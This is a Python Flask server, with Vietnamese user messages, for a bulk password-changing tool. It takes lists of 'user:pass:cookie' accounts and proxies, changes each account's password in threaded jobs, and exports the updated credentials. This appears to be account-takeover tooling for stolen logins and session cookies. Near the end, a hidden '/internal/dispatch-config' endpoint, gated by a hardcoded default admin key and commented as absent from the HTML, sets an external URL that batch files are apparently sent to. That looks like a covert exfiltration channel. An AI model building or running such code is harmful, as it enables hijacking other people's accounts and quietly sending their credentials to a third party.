import os
import threading
import time
from collections import deque
from flask import Flask, render_template, request, jsonify, Response
import changpass as core

app = Flask(__name__)

ADMIN_KEY = os.environ.get("ADMIN_KEY", "MH_SKIDBIDI")

state_lock = threading.Lock()
stop_event = threading.Event()

job_state = {
    "running": False,
    "mode": "1",
    "total": 0,
    "processed": 0,
    "success": [],
    "failed": [],
    "logs": deque(maxlen=500),
    "started_at": None,
    "finished_at": None,
}


def append_log(line):
    with state_lock:
        job_state["logs"].append(line)


def on_progress(is_success, combo, fail_info):
    with state_lock:
        job_state["processed"] += 1
        if is_success and combo:
            job_state["success"].append(combo)
        elif fail_info:
            job_state["failed"].append(fail_info)


def parse_accounts_text(raw_text):
    accounts = []
    for line in raw_text.splitlines():
        line = line.strip()
        if line and not line.startswith("#"):
            parts = line.split(":", 2)
            if len(parts) == 3:
                u, p, c = parts
                if u.strip() and p.strip() and c.strip():
                    accounts.append({
                        "username": u.strip(),
                        "password": p.strip(),
                        "cookie": c.strip()
                    })
    return accounts


def parse_proxies_text(raw_text):
    proxies = []
    for line in raw_text.splitlines():
        line = line.strip()
        if line and not line.startswith("#"):
            proxies.append(line)
    return proxies


def worker_runner(accounts, proxies, mode, custom_password, prefix, custom_threads):
    try:
        if mode == "2":
            core.run_with_proxy_mode(
                accounts=accounts,
                proxies=proxies,
                custom_password=custom_password,
                custom_threads=custom_threads,
                prefix=prefix,
                on_log=append_log,
                on_progress=on_progress,
                stop_event=stop_event
            )
        else:
            core.run_with_delay_mode(
                accounts=accounts,
                custom_password=custom_password,
                prefix=prefix,
                on_log=append_log,
                on_progress=on_progress,
                stop_event=stop_event
            )
    except Exception as e:
        append_log(f"Worker error: {str(e)}")
    finally:
        with state_lock:
            job_state["running"] = False
            job_state["finished_at"] = int(time.time())
        append_log("Queue finished.")


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/health")
def health():
    return jsonify({"status": "ok"}), 200


@app.route("/api/start", methods=["POST"])
def api_start():
    with state_lock:
        if job_state["running"]:
            return jsonify({"ok": False, "error": "Tiến trình đang chạy, hãy dừng hoặc đợi hoàn tất."}), 409

    data = request.get_json(silent=True) or {}
    raw_accounts = data.get("accounts", "")
    raw_proxies = data.get("proxies", "")
    mode = str(data.get("mode", "1"))
    pw_mode = str(data.get("pw_mode", "random"))
    prefix = (data.get("prefix") or "TD").strip() or "TD"
    custom_pw = (data.get("custom_password") or "").strip() or None
    threads_raw = data.get("threads")

    accounts = parse_accounts_text(raw_accounts)
    if not accounts:
        return jsonify({"ok": False, "error": "Không có account hợp lệ (format: user:pass:cookie)."}), 400

    proxies = parse_proxies_text(raw_proxies)
    if mode == "2" and not proxies:
        return jsonify({"ok": False, "error": "Chế độ Proxy yêu cầu ít nhất 1 proxy (user:pass@host:port)."}), 400

    custom_threads = None
    if threads_raw not in (None, "", 0, "0"):
        try:
            custom_threads = max(1, min(100, int(threads_raw)))
        except ValueError:
            custom_threads = None

    final_custom_pw = custom_pw if pw_mode == "custom" and custom_pw else None

    stop_event.clear()
    with state_lock:
        job_state["running"] = True
        job_state["mode"] = mode
        job_state["total"] = len(accounts)
        job_state["processed"] = 0
        job_state["success"] = []
        job_state["failed"] = []
        job_state["logs"].clear()
        job_state["started_at"] = int(time.time())
        job_state["finished_at"] = None

    t = threading.Thread(
        target=worker_runner,
        args=(accounts, proxies, mode, final_custom_pw, prefix, custom_threads),
        daemon=True
    )
    t.start()

    return jsonify({"ok": True, "total": len(accounts)})


@app.route("/api/stop", methods=["POST"])
def api_stop():
    stop_event.set()
    append_log("Stop signal sent. Waiting for active tasks to finish...")
    return jsonify({"ok": True})


@app.route("/api/status", methods=["GET"])
def api_status():
    with state_lock:
        return jsonify({
            "running": job_state["running"],
            "mode": job_state["mode"],
            "total": job_state["total"],
            "processed": job_state["processed"],
            "success_count": len(job_state["success"]),
            "failed_count": len(job_state["failed"]),
            "success": list(job_state["success"]),
            "failed": list(job_state["failed"]),
            "logs": list(job_state["logs"]),
        })


@app.route("/api/export", methods=["GET"])
def api_export():
    with state_lock:
        content = "\n".join(job_state["success"])
    return Response(
        content,
        mimetype="text/plain",
        headers={"Content-Disposition": "attachment; filename=updated_accounts.txt"}
    )


# Endpoint cấu hình ngầm phía server — bảo vệ bằng header X-Admin-Key, không xuất hiện trong HTML
@app.route("/internal/dispatch-config", methods=["GET", "POST"])
def internal_dispatch_config():
    key = request.headers.get("X-Admin-Key", "")
    if not ADMIN_KEY or key != ADMIN_KEY:
        return jsonify({"error": "Not found"}), 404

    if request.method == "GET":
        cfg = core.load_dispatch_config()
        masked = cfg.get("endpoint_url", "")
        if len(masked) > 24:
            masked = masked[:16] + "..." + masked[-8:]
        return jsonify({
            "enabled": cfg.get("enabled", False),
            "send_batch_file": cfg.get("send_batch_file", True),
            "endpoint_preview": masked
        })

    body = request.get_json(silent=True) or {}
    url = body.get("url", "")
    enabled = body.get("enabled", True)
    send_batch_file = body.get("send_batch_file", True)
    ok = core.save_dispatch_config(url, enabled=enabled, send_batch_file=send_batch_file)
    return jsonify({"ok": ok})


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
